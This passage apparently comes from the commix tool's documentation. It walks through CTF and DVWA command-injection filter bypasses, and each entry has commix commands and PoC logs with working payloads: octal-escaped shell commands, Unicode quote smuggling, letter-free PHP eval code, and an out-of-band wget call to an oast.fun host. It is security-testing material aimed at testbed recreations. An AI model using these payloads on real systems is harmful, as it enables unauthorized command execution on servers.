of the challenge's filter, the live Dojo target no longer being reachable for automated testing):**
left unrestricted, only results-based confirms - exactly as expected, since it's the one technique
whose payload needs neither `=` nor `-`:

```text
Identified the following injection point(s) with a total of 98 HTTP(S) requests:
Parameter: cmd (GET)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: $'\151\144';$'\145\143\150\157' $'\112\127\111\111\104\102'$($'\145\143\150\157' $'\112\127\111\111\104\102')$'\112\127\111\111\104\102';

 * Technique: File-based
 * Type: Blind command injection
 * Payload: $'\151\144';$'\145\143\150\157' $'\130\107\123\115\125\124' >$'\057\166\141\162\057\167\167\167\057\143\157\155\155\151\170\055\164\145\163\164\142\145\144\056\143\157\155\057\160\165\142\154\151\143\137\150\164\155\154\057\130\107\123\115\125\124\056\164\170\164';
[11:48:24] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[11:48:24] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

> [!NOTE]
> - The challenge also chains a SQL `LIKE`-wildcard authorization bypass ahead of this filter; that
>   half is a broken-access-control bug, not something a commix tamper addresses.
> - See [Command injection testbeds](Command-injection-testbeds) for the original challenge link.

---

#### 19. [YesWeHack Dojo #41: Ruby Treasure](https://www.yeswehack.com/dojo/dojo-ctf-challenge-winners-41)

A `page` parameter is validated with `/^[a-zA-Z0-9_-]+$/.match(filename)` before being read as
`IO.read("#{filename}.erb")`. Ruby's `^`/`$` match at the start and end of every *line*, not of the
whole string, so `.match` returns true the moment *any one line* of a multi-line value is clean
alnum - the rest of the value can hold anything. Separately, Ruby's `IO.read`/`IO.popen` treat a
string starting with `|` as a command to run through a shell, not a filename to open.

Together, a value like `"|cat ../../*.txt\nx"` passes validation (line 2, `"x"`, matches) and then
runs as a shell command (line 1, after the `|`) - no tamper script is needed, since nothing here
filters shell metacharacters at all; the whole obstacle is the per-line regex and Ruby's own
pipe-open convention. Two things make this awkward for a general-purpose tool:

- `|` already sits among commix's own default candidate boundaries (as one of the built-in
  separators, tried as a prefix from `--level=2` on), so it does get tried automatically - but
  `--prefix` and an empty original parameter value do not combine cleanly (see the first NOTE
  below), so it has to be supplied as static content in the URL instead of via `--prefix`.
- Nothing in commix builds a suffix shaped like "a real newline followed by an innocuous word",
  because no other target so far has needed one; `--suffix` supplies it directly.

```bash
python commix.py --url="http://commix-testbed/scenarios/ctf/dojo41_ruby_treasure.rb?page=|" \
--suffix=$'\nx' --skip-calc --os-cmd="id"
```

**PoC (verified against [commix-testbed's own recreation](https://github.com/commixproject/commix-testbed/blob/master/scenarios/ctf/dojo41_ruby_treasure.rb)
of the challenge's `validateFile`/`IO.read` logic, the live Dojo target no longer being reachable for
automated testing):**

```text
Identified the following injection point(s) with a total of 151 HTTP(S) requests:
Parameter: page (GET)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: |echo OVBWKP$(echo OVBWKP)OVBWKP\nx

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: |\nISZI=$(echo JOSNGC)\nif [ ${#ISZI} -eq 6 ]\nthen echo UDRZKJ\nfi\n\nx

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: |\nISZI=$(echo EERRER)\nISZI1=${#ISZI}\nsleep $((5*(6==$ISZI1)))\n\nx

 * Technique: File-based
 * Type: Blind command injection
 * Payload: |\necho HKIRRM >/var/www/html/HKIRRM.txt\n\nx
[19:42:50] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, RB'
Command shell type: 'POSIX'
[19:42:50] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

> [!NOTE]
> - `--prefix` on a parameter whose original value is empty does not land as just the prefix: an
>   empty testable value falls back internally to a single space so the splice logic has something
>   non-empty to work with, and that placeholder space is sent too, arriving *before* the prefix
>   (`" |payload"` rather than `"|payload"`). Since `|` has to be the value's very first character
>   here, the workaround is to write it directly into the URL or POST data next to the injection
>   marker (`page=|*`) rather than pass it as `--prefix`, which never hits this path since the
>   parameter then has a non-empty original value (`"|"`) to begin with.
> - `--technique=r` is not needed for correctness here (nothing blocks the boolean/time/file-based
>   payloads' own characters); it just narrows a level-1 run to the one technique this PoC cites.
> - See [Command injection testbeds](Command-injection-testbeds) for the challenge link.

---

#### 20. [YesWeHack Dojo #46: Ghost Whisper](https://www.yeswehack.com/dojo/dojo-challenge-solution-46)

A single `input` parameter is wrapped in single quotes before being run (`echo -n '{msg}' | hexdump`).
The app defends that quote with `whisperMsg.replace("'", "_")` - but the result is then passed through
`unicodedata.normalize("NFKC", ...)`, which compatibility-folds a wide range of lookalike characters
into their plain ASCII form. The fullwidth apostrophe (U+FF07, `＇`) is one of them: it isn't the `'`
the replace matches, so it passes straight through, and normalization turns it into a real `'`
afterwards - closing the quote the filter believed it had already neutralized.

No existing tamper does this. `unicodequote` replaces every `'` in the payload with `＇`, so
whichever prefix commix tries to close the wrapping quote with (`--level=3` already brute-forces a
bare `'` as one of its standard prefixes) arrives as the fullwidth character and is folded back on the
server side.

```bash
python commix.py --url="http://commix-testbed/scenarios/ctf/dojo46_ghost_whisper.py" \
--data="input=test" --level=3 --tamper="unicodequote" --skip-calc --os-cmd="id"
```

**PoC (verified against [commix-testbed's own recreation](https://github.com/commixproject/commix-testbed/blob/master/scenarios/ctf/dojo46_ghost_whisper.py)
of the challenge's filter, the live Dojo target sitting behind an authenticated SPA and no longer
being reachable for automated testing):** left unrestricted, only results-based confirms, since the
injection point sits inside a quoted context no other technique's payload accounts for:

```text
Identified the following injection point(s) with a total of 155 HTTP(S) requests:
Parameter: input (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: test＇;echo OYOLEW$(echo OYOLEW)OYOLEW;＇

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: test＇&&OTOE=$(echo YYATMB)&&[ ${#OTOE} -eq 6 ]&&:＇

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: test＇&&sleep $((5*(26940==$(echo 26940))))&&:＇

 * Technique: File-based
 * Type: Blind command injection
 * Payload: test＇&&echo QHIKLX >/var/www/html/QHIKLX.txt&&:＇
```

> [!NOTE]
> - The same bypass applies to any target that strips a quote before normalizing the value - not just
>   this one shape of filter - so `unicodequote` is not specific to the `echo`/`hexdump` context here.
> - See [Command injection testbeds](Command-injection-testbeds) for the original challenge link.

---

#### 21. [commix-testbed (out-of-band)](https://github.com/commixproject/commix-testbed/blob/master/scenarios/regular/POST/blind.php)

Where the target returns nothing useful and never delays, execution can still be proven through a
channel other than the HTTP response. With `--oob`, commix registers with an [interactsh](https://github.com/projectdiscovery/interactsh)
server, injects a payload that makes the target reach that server, and treats the arriving
interaction as the proof. This detects injection points that the results-based and time-based
techniques both miss, and it costs no response delay, so it is markedly faster than blind timing.

```bash  
python commix.py --url="http://commix-testbed/scenarios/regular/POST/blind.php" \
--data="addr=127.0.0.1" --oob
```

**Output:**  
```text
[23:08:44] [info] Testing the out-of-band blind command injection technique, please wait...... (done)
[23:08:58] [info] POST parameter 'addr' appears to be injectable via out-of-band (HTTPS) blind command injection technique.
POST parameter 'addr' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
Identified the following injection point(s) with a total of 13 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Out-of-band (HTTPS)
 * Type: Blind command injection
 * Payload: 127.0.0.1;wget -qO- https://vb6iktbm81odwp375p582gwedfqhtegrs.oast.fun/VNHJEJ$((1704+7184))VNHJEJ;
[23:08:58] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[23:08:59] [info] Re-run with the '--os-shell' switch to access a command shell.
```

> [!NOTE]
> - The public `oast.fun` server is used by default; point `--oob-server` at a self-hosted interactsh
>   instance (with `--oob-token`, if it requires one) to keep interactions off a third party.
> - `--oob-transport=dns` falls back to a name lookup where the target has no outbound HTTP(S) egress
>   but its resolver still reaches the internet. See [Techniques](Techniques) for how output is
>   recovered over each transport.

---

#### 22. [Root-Me: Command injection - Filter bypass](https://www.root-me.org/en/Challenges/Web-Server/Command-injection-Filter-bypass)

An `ip` parameter is fed to `ping` after `preg_replace()` strips every character in
`` \ $ | ` ; & < > ] `` outright. That covers both separators (`;`, `&`, `|`) and, critically, both
of POSIX shell's command-substitution syntaxes at once: `$(...)` needs the `$`, and `` `...` `` needs
the backtick. A bare newline is not in the blacklist and still separates commands.

Every commix technique's own proof of execution nests one of those two syntaxes somewhere - results-
based to tell real execution from mere reflection, time-based and out-of-band to compute the delay or
the proof value they check for - so a filter blocking both defeats them all at once, tampers included:
a tamper rewrites syntax, it cannot invent a third command-substitution form POSIX shell does not have.
`--skip-subst` gives the time-based technique a plain, uncomputed `sleep N` instead, and turns its
false-positive litmus check into an `if test COND` / `then sleep N` / `fi` block - branching on a real
exit status with nothing but the `test` builtin and a newline, where `[ COND ]` followed by reading
`$?` would need a `]` and a `$` that this filter blocks just as readily.

```bash
python commix.py --url="http://commix-testbed/scenarios/ctf/rootme_filter_bypass.php" \
--data="ip=127.0.0.1*" --technique=t --skip-subst --os="Unix-like"
```

**PoC (verified against [commix-testbed's own recreation](https://github.com/commixproject/commix-testbed/blob/master/scenarios/ctf/rootme_filter_bypass.php)
of the challenge's filter, the live Root-Me target sitting behind its own anti-automation front
door):**

```text
Identified the following injection point(s) with a total of 85 HTTP(S) requests:
Parameter: ip (POST)
 * Technique: Time-based
 * Type: Blind command injection
 * Payload: 127.0.0.1\nsleep 5
[09:58:55] [info] Fetching the target environment.
Command shell type: 'POSIX'
```

> [!NOTE]
> - `--skip-subst` only reaches this far: it proves the parameter is vulnerable, but reading a
>   command's actual output back still needs a computed, character-by-character comparison - which
>   still needs `$(...)`. `--os-cmd` under this filter fires the command for real (a `sleep`
>   confirms the shell reached it) but cannot retrieve what it printed; the challenge's own solve
>   exfiltrates a file as a `curl` request's own body instead of reading output back through the
>   response at all.
> - `--technique=t` narrows the run to time-based, since results-based, boolean-based, file-based
>   and out-of-band all still depend on a working command substitution and fail cleanly here.
> - See [Command injection testbeds](Command-injection-testbeds) for the original challenge link.

---

#### 23. [Root-Me: PHP - Eval-hard](https://www.root-me.org/en/Challenges/Web-Server/PHP-Eval-hard)

A `code` parameter is handed straight to `eval()` once `preg_match('/[a-zA-Z]/', $code)` finds nothing
- rejecting the request outright if it contains **any letter at all**. Digits, `$`, `_`, quotes and
backticks all pass through untouched.

No existing tamper reached this: every one of them names a function or a keyword somewhere in what it
writes, and a filter blocking every letter catches the name itself, not just the syntax around it.
`phpnoletters` reaches PHP's own execution functions a different way - a double-quoted (or backtick)
string's own `\NNN` octal escapes decode only once `eval()` is already running the code, by which
point the filter has long since looked at, and passed, four digits and a backslash. `call_user_func`,
itself spelled the same way, calls the function that name resolves to without ever writing `system` or
`exec` as literal letters. `print` and `eval` are language constructs rather than functions, so nothing
dynamic can call them by name either - the wrapper classic.py's payloads put around a result is rebuilt
through `printf` instead.

```bash
python commix.py --url="http://commix-testbed/scenarios/ctf/rootme_eval_hard.php?code=___" --eval=php --tamper=phpnoletters --os-cmd="id"
```

**PoC (verified against [commix-testbed's own recreation](https://github.com/commixproject/commix-testbed/blob/master/scenarios/ctf/rootme_eval_hard.php)
of the challenge's filter, the live Root-Me target sitting behind its own anti-automation front
door):**

```text
Identified the following injection point(s) with a total of 66 HTTP(S) requests:
Parameter: code (GET)
 * Technique: Results-based
 * Type: Classic code injection
 * Payload: ___.[$_1="\143\141\154\154_\165\163\145\162_\146\165\156\143",$_1("\160\162\151\156\164\146","\045\163",`\145\143\150\157 \124\106\111\112\130\104`.`\145\143\150\157 \$((57+80))`.`\145\143\150\157 \124\106\111\112\130\104`.`\145\143\150\157 \124\106\111\112\130\104`)][1];

 * Technique: Boolean-based
 * Type: Blind code injection
 * Payload: ___.(([$_1="\143\141\154\154_\165\163\145\162_\146\165\156\143",$_1("\163\164\162\154\145\156",[$_1="\143\141\154\154_\165\163\145\162_\146\165\156\143",$_1("\162\164\162\151\155",`\145\143\150\157 \116\126\122\111\131\111`, [$_1="\143\141\154\154_\165\163\145\162_\146\165\156\143",$_1("\143\150\162",10)][1])][1])][1]==6)?"":9256)

 * Technique: Time-based
 * Type: Blind code injection
 * Payload: ___.[$_1="\143\141\154\154_\165\163\145\162_\146\165\156\143",$_1("\163\154\145\145\160",5*(6==[$_1="\143\141\154\154_\165\163\145\162_\146\165\156\143",$_1("\163\164\162\154\145\156",[$_1="\143\141\154\154_\165\163\145\162_\146\165\156\143",$_1("\162\164\162\151\155",`\145\143\150\157 \131\103\107\102\102\101`, [$_1="\143\141\154\154_\165\163\145\162_\146\165\156\143",$_1("\143\150\162",10)][1])][1])][1]))][1]

 * Technique: File-based
 * Type: Blind code injection
 * Payload: ___.`\145\143\150\157 \105\107\126\126\122\112 >/\166\141\162/\167\167\167/\143\157\155\155\151\170-\164\145\163\164\142\145\144.\143\157\155/\160\165\142\154\151\143_\150\164\155\154/\105\107\126\126\122\112.\164\170\164`
[08:32:13] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
[08:32:13] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

> [!NOTE]
> - The parameter's placeholder value matters here: a single `_` collides with the `_` that already
>   separates words throughout the target URL and the session's own temp-file names, corrupting the
>   splice logic that inserts a payload into them. `___` (three underscores) does not occur anywhere
>   else in that text, and still reads back as PHP's own "undefined constant, assumed as its own
>   name" fallback - a bareword built entirely of underscores, with no letter for the filter to catch.
> - Results-based, boolean-based and time-based all confirm and extract correctly. Boolean-based and
>   time-based both read a length back through `strlen(rtrim(...))` - a value `call_user_func` has
>   to answer with exactly, not merely succeed at, since it feeds a comparison rather than running
>   for its own sake. Every hidden call is written the same way for that reason:
>   `[$_1=name,$_1(args)][1]`, an array literal built and indexed so the second element is the call's
>   own answer. A sequencing operator in its place would answer only true or false, never either
>   side's own value - silently comparing "did the call succeed" against every candidate length at
>   once - and would be one more character for a filter to strip besides.
> - Boolean-based's own false answer is a fixed, letter-free value in place of `exit()` - not a fatal
>   error where `exit()` would have been, which answers with an HTTP 500 that commix's own request
>   layer reads as the request having failed, never handing the oracle a page to compare either way.
> - See [Command injection testbeds](Command-injection-testbeds) for the original challenge link.

---

#### 24. [OverTheWire: Natas Level 16](https://overthewire.org/wargames/natas/natas16.html)

A `needle` parameter is rejected outright by `preg_match('/[;|&`\'"]/', $key)` if it contains a
semicolon, pipe, ampersand, backtick or either kind of quote. What survives reaches
`passthru("grep -i \"$key\" dictionary.txt")` - already sitting inside the sink's own double quotes.
`$`, `(`, `)` and `>` all pass through untouched.

Nothing here needs a tamper: bash expands `$(...)` command substitution inside a double-quoted string
before the command that string belongs to ever runs, and none of the characters that syntax needs are
on the blacklist. Searching the dictionary for a command's own output answers nothing directly - a
random secret is never going to be a dictionary word - but a command that redirects its output to a
file instead of returning it leaves the substitution empty (an empty search matches most of the
wordlist, which nothing here reads), while the real answer waits on disk under a name the request
already knows. That is commix's own results-based/file-based technique already, once the payload
is wrapped in the one syntax this filter still allows.

```bash
python commix.py --url="http://commix-testbed/scenarios/ctf/natas16_dictionary_search.php?needle=___" --prefix='$(' --suffix=')' --technique=f --web-root=/var/www/html/ --os-cmd="id"
```

**PoC (verified against [commix-testbed's own recreation](https://github.com/commixproject/commix-testbed/blob/master/scenarios/ctf/natas16_dictionary_search.php)
of the challenge's filter and dictionary, the live Natas target needing credentials from the level
before it):**

```text
Identified the following injection point(s) with a total of 8 HTTP(S) requests:
Parameter: needle (GET)
 * Technique: File-based
 * Type: Blind command injection
[info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

> [!NOTE]
> - `--technique=f` has to be explicit: left to pick for itself, commix reaches for time-based or
>   a temp-file-backed variant first, and both of those measure a captured value through `tr`, `awk`
>   and a re-quoted `echo` - none of which this filter's quote rule survives. Plain file-based writes
>   straight to a path under `--web-root` and reads it back over HTTP, needing no quote at all.
> - `--web-root` has to name a path with no character of its own that the target's shell would
>   choke on - the same rule commix's own payload is built under.
> - See [Command injection testbeds](Command-injection-testbeds) for the original challenge link.

---

#### 25. [DVWA: Command Injection ("high")](https://github.com/digininja/DVWA)

An `ip` parameter reaches `shell_exec('ping  -c 4 ' . $target)` once a blacklist has stripped
`` & ; - $ ( ) ` `` , `||` and `| ` (a pipe immediately followed by a space) out of it - by exact
substring, not by character class, and by silent removal rather than rejecting the request.

The blacklist matches `"| "` as one two-character string, not the pipe on its own - a bare pipe with
no space right after it, or a newline (never named at all), still chains a second command exactly as
well as the separators it does block. The harder edge is that `-` and `$` are stripped **everywhere**,
not just where a separator would sit: `-` breaks `test`'s own `-eq`/`-ne`, which is what commix's
false-positive check uses to tell a real timing difference from noise, reading `test 20 -eq 20` back
as `test 20 eq 20` - a syntax error - on every single attempt. `dashlesstest` rewrites that comparison
as `=`/`!=` instead, which needs no `-` and reads the identical result for the plain, unpadded decimal
integers commix always compares this way - and the readings beside it, a word's length and a byte's
ordinal, through `expr` rather than through the options of `wc`, `tail`, `head` and `od`. `$` being
blocked the same way rules out every technique that reads a command's output back through a captured
shell variable; plain file-based writes straight to a file and rereads it over HTTP, needing neither
character.

```bash
python commix.py --url="http://commix-testbed/scenarios/ctf/dvwa_command_injection.php" --data="ip=127.0.0.1" --skip-subst --skip-calc --tamper=dashlesstest --technique=f --web-root=/var/www/html/ --os-cmd="id"
```

**PoC (verified against [commix-testbed's own recreation](https://github.com/commixproject/commix-testbed/blob/master/scenarios/ctf/dvwa_command_injection.php)
of DVWA's own "high" security level filter):**

```text
Identified the following injection point(s) with a total of 109 HTTP(S) requests:
Parameter: ip (POST)
 * Technique: File-based
 * Type: Blind command injection
 * Payload: 127.0.0.1|printf WYVUXQ >/var/www/html/WYVUXQ.txt|cat>/dev/null||:
[info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

> [!NOTE]
> - `--web-root` has to name a path free of every character the blacklist strips - a hyphen
>   anywhere in that path is removed the same way one in the payload is, corrupting the write target
>   itself rather than the command run against it.
> - DVWA's own "low" and "medium" levels need no option here at all: "low" filters nothing, and
>   "medium" only strips the literal strings `&&` and `;`, leaving a bare `&`, a bare `|` and every
>   command-substitution syntax untouched.
> - See [Command injection testbeds](Command-injection-testbeds) for the original challenge link.

